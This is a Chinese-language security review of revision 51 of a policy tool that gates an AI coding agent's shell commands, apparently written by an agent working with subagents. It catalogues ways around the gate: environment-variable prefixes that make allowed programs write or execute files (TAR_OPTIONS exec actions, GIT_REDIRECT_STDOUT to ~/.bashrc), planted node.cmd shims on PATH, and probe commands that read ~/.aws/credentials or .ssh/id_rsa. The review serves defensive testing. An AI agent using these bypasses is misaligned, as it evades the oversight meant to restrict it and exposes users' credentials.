  - 同样的 PATH 下 `cmd /d /c claude` 运行的是 `"<目录>\tools;extra"` 里那个（"1.0.0 real-entry"）。
  - 子代理另量到 `git` 也从那里找，`git-bare-repository` 的结论就由一个谁都不会运行的 git 给出。
  - 目录名里带 `;` 很少见。
- **脱离的子进程（修订 51 带来的）**：
  - `claude.cmd` 用 PowerShell 的 `Start-Process` 启动一个隐藏的 `ping`。
  - `_run_version` 返回 None，`doctor` 警告 "does not run"，并在临时目录里留下 `bk-doctor-*`。修订 50 报出版本。
  - 原因：子进程还在，临时目录删不掉。
  - 真实的 Claude Code 会不会留这样的子进程，没有量。
- **PATH 里的 `..`（早就有，修订 51 换了指向）**：
  - PATH 以 `..` 开头，临时目录的上一层放一个 `node.cmd`。修订 51 运行了它（报 "v0.0.0-planted"）。
  - 修订 50 在项目目录里运行，`..` 指项目的上一层，那里没有，运行的是真的 node。
  - 两棵树都按工作目录解析相对的 PATH 项，修订 51 把它们指向的地方从项目的上一层换成了临时目录的上一层。
- **临时目录带 `;`（早就有）**：
  - `tempfile.tempdir` 是一个仓库里的 `<仓库>\t;x` 时，`GIT_CEILING_DIRECTORIES` 被 git 按 `;` 拆开，`git rev-parse --show-toplevel` 找到了 `<仓库>`（退出码 0；普通的临时目录是 128）。
  - 子代理另量到，全局配置用 `includeIf "gitdir:…"` 对那个仓库设 `explicit` 时，`doctor` 说通过，git 照样运行程序。

### R51-13（低，修订 51 带来的，更严）：`~` 后面字面的 `$`

`env-value-expanded` 的判断是"词会展开，并且去掉引号之后有 `$` 或反引号"。值以没加引号的 `~` 开头时，词总是"会展开"。所以：
- `LANG=~/'$X' ls`、`GIT_COMMITTER_NAME=~"\$Y" git log` 在修订 51 是灰色，修订 50 是放行，默认策略，三种会话，两台假机器。
- `$` 其实是字面的，bash 不展开它。

两棵树都不送审：前缀本来就带 `env:名字`。只是更严。

### R51-14（低）：`shadowed` 的几种文字

`cprobe.py`，两棵树。

- **部分盖住的计数（早就有）**：
  - 设置：`allow-cat` 的测试有 `cat a`、`cat b`（放行）、`cat c.txt | zork`（灰色）、`cat d.txt && wget …`（问）。
  - 两棵树都说"被更严的规则盖住了 8 次运行里的 4 次"，这 4 次都是同一行里另一个命令决定的。
  - 修订 51 只在"全部盖住"那一支用了 R50-9 的规则。全部三条都在别处时，新文字是对的（"另一个命令决定"），修订 50 点名 `ask-wget`。
- **新计数不说机器（修订 51 带来的）**：
  - 加一条只在 Windows 上的 `deny-cat-w`，测试 `cat a|b|c.txt | zork`。
  - 新文字是"被 `deny-cat-w` 盖住……（其中 3 次运行是同一行另一个命令决定的）"：6 次运行，`deny-cat-w` 只在 Windows 上起作用。
  - 计数按测试乘机器，不说哪台、不给总数。规格修订 46 起列表按测试计数。
- **点名配套规则（修订 51 带来的）**：
  - 放行 `npm test` 的提议带两条配套的 ask，测试 `npm test -- k && wget …` 在读过不可信内容和项目被标记时是问。
  - 新文字说它"被本提议的 `ask-npm-test-after-untrusted`、`ask-npm-test-in-marked-project` 盖住"。
  - 规格 §8.1 说只被自己的配套规则盖住不算盖住。原因：`by_own` 仍按整行的决定规则比，点名的规则却按同一个动作找。
  - 拒绝（`allow-after-untrusted`）两棵树相同。
- **金丝雀（早就有）**：
  - 测试 `cat x.txt BOUNDKEEP_CANARY` 是拒绝，两棵树都说"被 `m0-canary`（已在策略里）盖住……自己编辑策略文件"。
  - `m0-canary` 是保留的规则名，策略文件里写不了，这个建议做不到。
  - 子代理另量到：标记在同一行的任何地方（另一个命令里、注释里）都算。

只影响警告文字，拒绝、写入、改写 `expect` 两棵树相同：子代理比了 48 条手写的提议和基准的 49 条回答。

### R51-15（信息）：没写的代价

- **`cmd-set-env` 按文字匹配**：
  - `cmd /c 'git commit -m "set version=2"'`、`echo set X=1` 这样只是文字里有 `set 名字=` 的行，修订 50 送审，修订 51 直接问；
  - PowerShell 里 `Remove-Item Env:FOO`、`Set-Item Env:FOO bar` 写任何名字都不送审。
  - 没有后端时不变。
- **单独的 `local GIT_REDIRECT_STDOUT=~/.bashrc`** 由灰色变成拒绝。
  - 复核代理量到，bash 在变量已经导出或开着 `set -a` 时会把它传给 git，所以多数情形不算误判。
  - 纯误判的只有 bash 从不导出的写法：`export -n 名字=`、`名字[i]=`、`declare -a`。
  - 加了引号的 `~`（bash 写到当前目录下的 `~/`）也是误判，前缀和重定向修订 51 之前就这样读错。
- **小写的名字**（`cases_h.py`，我补量的）：`is_arguments_env` 不分大小写比。
  - 默认策略下 `more=1 cat README.md`、`unzip=yes ls`、`zipinfo=1 git status`、`bzip=1 grep -e x README.md` 由放行变成灰色，三种会话、两台假机器都一样；对照 `foo=1 cat README.md` 仍放行。
  - `f() { local gzip=1; ls; }; f`、`read unzip < CHANGELOG.md; ls` 由送审变成不送审。
  - Windows 上原生程序读环境变量不分大小写，复核代理量到 Windows 的 `more.com` 认 Git Bash 导出的小写 `more`，所以 Windows 一侧不全是代价。
- **项目标记**（`mprobe.py`）：
  - 读过不可信内容的会话里，`GIT_COMMITTER_NAME="$WHO" git commit -m wip`、`GIT_AUTHOR_NAME="$N" git stash` 由放行变成灰色，并且给项目打上 `hidden-write` 标记。修订 50 不打。
  - 之后在所有会话里，受信任项目的 `pytest`、`ruff` 等都要问，直到 `boundkeep taint clear`。
  - 灰色的 `git commit` 打标记的机制早就有，修订 51 扩大了它管到的行。
  - 另：`python --check-hash-based-pycs never -m pip index versions requests` 现在是污染来源（R50-10 修好的结果，对）。
- **`doctor`**：
  - `claude` 是按当前目录找版本的 shim（规格说开发机的 claude 经 mise），只在项目里钉了版本时，`_run_version` 在临时目录里运行，`doctor` 由报出版本变成警告 "does not run (a broken shim?)"。
  - 家目录或其他上层目录里钉的仍找得到。

### R51-16（信息）：文字

- **规格 §8.1 第 1374 行，`docs/policy-nl.md` 第 122 行**：
  - "所以写受保护的文件照样拒绝"不成立（R51-2）。
  - "`cmd /c` 的字符串里有 `set 名字=` 时也不送审"对 `@set` 不成立（R51-3）。
  - `docs/threat-model.md` 第 53 行仍是修订 50 的文字，没有列这些残余。
- **规格第 1377 行、`pipeline.py`、`event.py`、`psprograms.py` 的注释**：
  - 不送审的理由写成"请求列出的参数里没有它们"或"请求里没有赋值"。
  - 修订 30 起请求带命令全文，`export`、`Set-Item Env:`、`cmd /c set` 那几种的赋值也在它们自己那个动作的参数里。
  - 请求里没有值，只在值来自文件或命令替换时。
  - `gprobe.py`：修订 50 送审这些行时，请求的 `command` 是全文。
- **规格第 1377 行、`docs/policy-nl.md`、`docs/threat-model.md` 说"在任何程序前面"**：
  - PowerShell 的 `env TAR_OPTIONS=… tar` 是灰色、送审，没有 `env-arguments`；`env GIT_REDIRECT_STDOUT=… git show` 不记路径。
  - 修订 51 的记录在"没有做"里写了 PowerShell 不剥 `env`，规格那句没写。
  - `time`、带引号的名字见 R51-1。
- **`docs/policy-nl.md` 第 121 行**：`env-value-expanded` 没说送不送审。带它的行都是前缀，都带 `env:名字`，两棵树都从不送审。
- **`docs/policy-nl.md` 第 68 行**：只写了"点名盖住它的规则"，没写修订 50 起的"另一个命令决定"和修订 51 的"（其中 N 次……）"两种文字。
- **`docs/threat-model.md` 第 57 行**：还写"修订 50 起在家目录和仓库之外各问一次"，修订 51 只问一次。
- **规格第 1377 行、`programs.py` 的注释说这些变量"当作命令行参数读，值能点名任何文件"**：
  - gzip 1.13 拒绝 `GZIP` 里的操作数（"non-option in GZIP environment variable"），只接受几个开关，所以对这个 gzip 只是更严。
  - tar 1.35 拒绝 `TAR_OPTIONS` 里的 `-T`、`--files-from` 和操作数，但子代理量到 `-f`、`-C`、`--index-file`、`--to-command=`、`--checkpoint-action=exec=` 都有效，后两个运行程序，比注释说的还重。
  - bzip2 1.0.8 把 `BZIP2` 里的词当文件读（我量的，打印了假的凭据）。
- **规格第 1383 行**：`shutil.which` 的说法在 3.11 上不成立（R51-8）。
- **`doctor` 的两处说明（子代理量的，两棵树相同）**：
  - 通过时的文字没说限度：agent 的命令所在的 shell 可以在之后加 `GIT_CONFIG_PARAMETERS`（`~/.bash_profile` 加 `bash -l`、`~/.bashrc` 加 `bash -i`、`BASH_ENV`），`doctor` 问的是它自己的环境。我量了 `.bash_profile` 那种：`bash -c` 只看到全局的 `explicit`，`bash -lc` 多了 `command all`。
  - 值不是 `explicit` 或 `all` 时 git 落到长得像仓库的目录上就停下。
  - 一个没有值的键让 git 2.48.1 崩溃：在那种布局里退出码 -1073741819（0xC0000005）。普通目录里不崩溃。

## 3. 核对过、是对的

- **记录里的说法**：
  - 第 20 行：单条规则下不再放行的写法，我换了写法重量，修订 51 灰色、修订 50 放行（`cases_f.py`、`cases_g.py`），对照的无害写法两棵树都放行。被换掉的写法是：
    - `pip list --exclude -- --extra-index-url=…`
    - `uv tree -i 网址`
    - `npm view x --scope -lC ./web`
    - `npm view lodash --scope -sC ../other`
    - `RUSTUP_TOOLCHAIN=stable-gnu cargo tree`
    - `RUSTUP_HOME=../rh cargo tree`
  - 第 21 行（`dnode.py`）：当前目录里放的 `node.cmd`，修订 51 不运行，修订 50 运行。只有先去掉 `NoDefaultCurrentDirectoryInExePath` 才量得出来。
  - 新测试 90 条在新代码上通过（32 秒）。在旧代码上 66 条失败、变异 41 个存活 2 个，都在暂停之前核对过。
  - 子代理核对：新测试收集到 90 条；`_ARGUMENTS_ENV` 的 12 个名字和规格第 1377 行一致；修订 51 的 R50-8、R50-9 测试在旧代码上 4 条失败、1 条通过。
- **当作参数读的变量**（子代理量的，我抽查了一部分）：
  - `GREP_OPTIONS` 在前缀、`+=`、小写、子 shell、花括号、管道、函数、`if`/`for` 里、`bash -c`、`exec`、`command`、`nice`、`xargs`、`find -exec env`、`env`（`-i`、`--`、`-S`）、`sudo` 里都灰色、不送审。
  - `export`、`declare -x`、`set -a`、`read`、`printf -v`、`declare -n`、`for` 也一样。
  - 默认策略在三种会话里没有一种前缀写法放行。
  - O-9 的原例：修订 50 放行，修订 51 灰色。
- **带展开的值**：
  - `$X`、`${X}`、`${!X}`、`$(…)`、反引号、`$((…))`、`$"…"`、混合引号都认。
  - `'$T'`、`$'\x24T'`、`\$T`、单独的 `$`、`~` 不算。
  - 新原因不盖住更严的结论：`TIME_STYLE="+$(cat ~/.aws/credentials)" ls -l` 仍拒绝。
- **`GIT_REDIRECT_*`**：
  - 用 `=` 写在这些命令和位置里都按路径记，受保护的目标拒绝（`.git/hooks` 问），两台假机器、三种会话都一样：`export`（含 `--`）、`declare -x`/`-gx`、`typeset -x`、`readonly`、函数里的 `local`、`builtin`/`command`/`eval export`、`set -a`、只有赋值、先赋值再 `export`、`env`、`sudo`。
  - 真实的 git 2.48.1 认这些写法，子代理量的。
- **PowerShell 与 cmd 的字面写法**：
  - `$env:`、`${env:}`、`Set-Item`/`si`/`New-Item`/`Set-Content`/`Add-Content`/`Clear-Item`/`Remove-Item`/`Copy-Item`/`Rename-Item` 写 `Env:` 都不送审。
  - cmd 的 `set`、`SET`、`set "X="`、`(set`、`call set`、`if … set`、`for … do set`、`/v:on`、`/k` 都不送审。
  - 读（`Get-Item Env:X`）不受影响。
- **选项**（子代理两份网格，约 3.05 万行）：
  - 新的 `_written_options` 比的名字是旧的超集。
  - clap（uv、cargo）不把 `--` 当值，所以那两个程序在 `--` 处停是对的。
  - uv、cargo 不接受缩写。
  - `-i`、`-p` 在 uv 里的别的意思只在 `python install`、`publish` 里，代价小。
  - 日常写法（`pip list -o`、`uv tree -d 2`、`npm ls -a`、`uv run -q pytest`）没有变。
- **编译检查**：
  - 48 条手写提议在两棵树上拒绝、写入、改写 `expect`、要写的测试全部相同。
  - 基准的 49 条回答中 38 条报告逐字节相同，9 条是解析时就拒绝的，两棵树一样。
  - R50-8、R50-9 照规格：`shadowed` 不再点名决定另一个命令的规则；判决相同、规则不同时一条测试一行。
- **`doctor`**：
  - R50-6（`GIT_CONFIG`）、R50-7（条件引入）、R50-5（`node.cmd`）、R50-12（引号、没有盘符的根路径）都修好了，用真实的 git 2.48.1 在一次性目录里量过，子代理量的。
  - 临时目录的长名、8.3 短名、联接点、大小写，以及带空格、中文、`&`、`%`、`^`、`!`、括号的名字，`GIT_CEILING_DIRECTORIES` 都挡住了向上找，只有 `;` 不行（R51-12）。
- **污染来源与项目标记**：
  - 新原因不改联网和搬运代码的判断，唯一变化是 R50-10 修好的那一条。
  - `export GIT_REDIRECT_*` 现在记写路径，项目内的相对值会打标记（更严）。
- **默认策略**：子代理两份网格上，没有一行由灰色或更严变成放行。唯一少了标记的一类是 R51-11，真实的 Python 拒绝运行它。
- 仓库没有改动：做完时 `git status --short` 是空的，HEAD 是 `96ae17e`。
- **查漏子代理列了 8 处没人量过的地方**。我量了两处有可能和 O-9 同样严重的，没有放行：
  - Git Bash 运行时自己读的变量（`cases_i.py`、`cases_j.py`、`real_h.sh`）：
    - Git Bash 的 `/tmp` 不跟着子进程的 `TMP`、`TEMP` 走：前缀、`export`、两个都设，`cat`、`grep` 都找不到放在新 `TMP` 里的文件；原生的 git 拿到的 `/tmp` 也是父进程的临时目录。
    - `MSYS_NO_PATHCONV=1`、`MSYS2_ARG_CONV_EXCL='*'` 放在 `git diff --no-index /dev/null /Users/<名字>/…` 前面时：`.ssh/id_rsa`、`.aws/config`、`.claude/settings.json` 拒绝，`.boundkeep/policy.yaml` 问；`git diff --no-index` 对项目里的文件本来就是灰色。
  - 分几句拼出来的 `GIT_REDIRECT_*` 值、不带盘符的路径：拒绝变成问，不送审，写进了 R51-2。
  - 没有量的五处：
    - 真实宿主里 `export` 的变量会不会留到下一次工具调用（`CLAUDE_ENV_FILE` 一类会被宿主读进来的文件）：要在 Claude Code 里跑，可以加进冒烟脚本的 readings。
    - `doctor` 从 PATH 上排在前面的绝对目录（`uv run` 的 `.venv\Scripts`、`%APPDATA%\npm`）和 VS Code 扩展目录里找到的程序：`check_claude_code` 取 `~/.vscode/extensions/anthropic.claude-code-*` 排序后的最后一个。
    - 修订 51 每个新分支各做一个变异：记录的 41 个变异我只核对了日志，没有逐个重做。
    - PowerShell 7：这台机器没有 pwsh。
    - 装了两份 git、`safe.bareRepository` 只设在其中一份的系统配置里时，`doctor` 和 agent 用的 git 可能不是同一个。
  - 还有一处它建议在 WSL 或容器里量：apk、gem、pnpm、yarn、conda、dnf 的选项会不会把 `--` 当值。这台机器上没有这些程序，没有量。

## 4. 建议

按顺序，都先改规格：

1. **O-10 马上堵**：
   - 做法：`POSIXLY_CORRECT` 在任何程序前面、任何设法里都是灰色（像 `env-arguments` 一样不送审），或者设了它时对 GNU 工具按"在第一个操作数处停"来读，后面的词都记成路径。
   - 前一种最简单，代价是 `POSIXLY_CORRECT=1 …` 这种少见的写法要问。
   - 它不需要任何前提，是高危。
2. **R51-1**：
   - `time`（含 `-p`、`--`）后面的 `名字=值` 按前缀处理；
   - `env`、`sudo` 按去掉引号之后的文字判断赋值。
   - 这是解析器的错，修它不牵涉名单的设计。
3. **R51-2**：
   - `+=` 去掉 `+` 再比；
   - 赋值和 git 之间有 `cd` 时，相对的值按"不确定"处理（灰色、不送审），或者两个目录都记；
   - `printf -v`、`declare -n` 设到这几个名字时灰色、不送审。
   - 改规格第 1374 行和 `docs/policy-nl.md` 第 122 行的说法，`docs/threat-model.md` 第 53 行补上残余。
4. **R51-4、R51-5、R51-3：要使用者先定设计**（见第 5 节），名单一处一处补补不完。不管怎么定，下面几处可以先做：
   - npm 的名单去掉所有前导横线再比；
   - uv 加 `-f`，`-f=值` 拆开；
   - pip 加 `-f`，缩写放宽到一个字母；
   - `ps-env-write` 认 `environment` 标签；
   - `cmd-set-env` 的正则在 `set` 前面也认 `@`，`set /p` 也算。
5. **R51-8**：`_on_path` 不用 `shutil.which`，自己按 PATH 找（只找绝对的项），或者把最低版本提到 3.12。前一种不改支持范围。
6. **R51-6、R51-7**：
   - 解释器扫描在第一个操作数处停（Python 的规矩），`-m` 只在它之前算；
   - PowerShell 括号里只有一个常量字符串时，按那个字符串记路径。
7. **R51-12、R51-14**：
   - `doctor` 先去引号再拆（按 cmd 的规矩，引号里的 `;` 不拆）；临时目录删不掉时只说明，不当成运行失败；
   - `shadowed` 的部分计数也按 `Run.beside` 算，`by_own` 按同一个动作比，新计数按测试计并写明机器，金丝雀不点名。
8. **R51-9 到 R51-11、R51-13、R51-15、R51-16**：
   - 运行器认合写的短选项，`cargo +路径` 灰色；
   - `_after_module` 遇到 `-m` 不当值；
   - `~` 的判断看原文里的 `$`；
   - 补测试，改文字，把代价写进规格。

## 5. 名单要不要换做法

这是第三次在同一类上查到漏的：修订 49 的复审 O-8（`GIT_REDIRECT_*`），修订 50 的复审 O-9（`GREP_OPTIONS`），这次的 `POSIXLY_CORRECT`、`TAPE`、`LESSKEYIN`、`RUSTUP_FORCE_ARG0`、`ZIP`。原因相同：命令前缀里的变量会改变被放行的程序做什么，而判决只看名单里写了的变量。选项的写法（R51-5）和设变量的写法（R51-1 到 R51-3）是同一个问题的另两面。

- **A. 按名字补**：
  - 这次查到的进名单。
  - 代价最小，但下一次复审大概还会查到新的。
- **B. 放行的程序前面只认无害名单（修订 50 复审第 5 节的做法 C）**：
  - 默认策略和使用者规则放行的程序，前缀变量只认一份无害名单：通用的（`LANG`、`LC_*`、`TZ`、`NO_COLOR`、`CI`、`TERM`、`PYTHONUNBUFFERED` 等）加每个程序自己的（git 已经有）。
  - 名单外的一律灰色，不送审。
  - 名单漏了只多问，不会放行。代价要先量：语料和评测集里前缀变量的行有多少会由放行变成问。
- **C. 任何前缀变量都灰色**：
  - 最简单，最彻底。
  - 代价最大，`LANG=C ls`、`NO_COLOR=1 git status` 都要问。

另外，不管选哪种，都可以加一道**按文字**的检查：命令全文里出现 `GIT_REDIRECT_`、当作参数读的变量名、代码变量名（不分大小写），整行不送审。
- 它管不了判决（拒绝要靠记下的路径），但能一次接住 R51-1、R51-3 那些"送审"的写法，不用一种一种认。
- 代价是提到这些名字的行（比如提交说明里写了 `GIT_REDIRECT_STDOUT`）有后端时也直接问。

我的建议是 B 加按文字的检查。先量 B 的代价；在那之前按 A 把 O-10 和这次查到的名字补上。
